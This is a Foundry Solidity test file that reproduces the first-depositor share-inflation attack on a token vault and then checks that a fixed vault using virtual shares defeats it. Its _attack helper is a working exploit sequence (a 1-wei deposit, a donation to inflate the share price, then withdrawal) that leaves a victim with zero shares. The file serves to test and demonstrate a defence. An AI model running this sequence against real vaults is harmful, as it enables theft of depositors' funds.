// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {MockERC20} from "../src/utils/MockERC20.sol";
import {InflatableVault, VaultFixed} from "../src/VaultInflation.sol";

interface IVault {
    function deposit(uint256) external returns (uint256);
    function withdraw(uint256) external returns (uint256);
    function balanceOf(address) external view returns (uint256);
}

contract VaultInflationTest is Test {
    MockERC20 token;
    address eve = makeAddr("eve");
    address alice = makeAddr("alice");

    function setUp() public {
        token = new MockERC20("Token", "TKN");
        token.mint(eve, 1 ether + 1);
        token.mint(alice, 1 ether);
    }

    /// Eve: deposit 1 wei, donate 1e18, wait for Alice, withdraw everything.
    function _attack(IVault vault) internal returns (uint256 aliceShares) {
        vm.prank(eve);
        token.approve(address(vault), type(uint256).max);
        vm.prank(alice);
        token.approve(address(vault), type(uint256).max);

        vm.startPrank(eve);
        vault.deposit(1);
        token.transfer(address(vault), 1 ether); // donation inflates share price
        vm.stopPrank();

        vm.prank(alice);
        aliceShares = vault.deposit(1 ether);

        uint256 eveShares = vault.balanceOf(eve);
        vm.prank(eve);
        vault.withdraw(eveShares);
    }

    function test_FirstDepositorStealsVictimDeposit() public {
        InflatableVault vault = new InflatableVault(address(token));
        uint256 aliceShares = _attack(IVault(address(vault)));

        assertEq(aliceShares, 0, "victim received zero shares");
        assertEq(token.balanceOf(eve), 2 ether + 1, "attacker took the victim's 1 ETH");
    }

    function test_VirtualSharesMakeAttackUnprofitable() public {
        VaultFixed vault = new VaultFixed(address(token));
        uint256 aliceShares = _attack(IVault(address(vault)));

        assertGt(aliceShares, 0, "victim gets shares");
        assertLt(token.balanceOf(eve), 1 ether + 1, "attacker ends with LESS than they started");

        // Alice redeems and keeps most of her deposit (part of Eve's donation even goes to her)
        vm.prank(alice);
        vault.withdraw(aliceShares);
        assertGt(token.balanceOf(alice), 0.99 ether);
    }
}
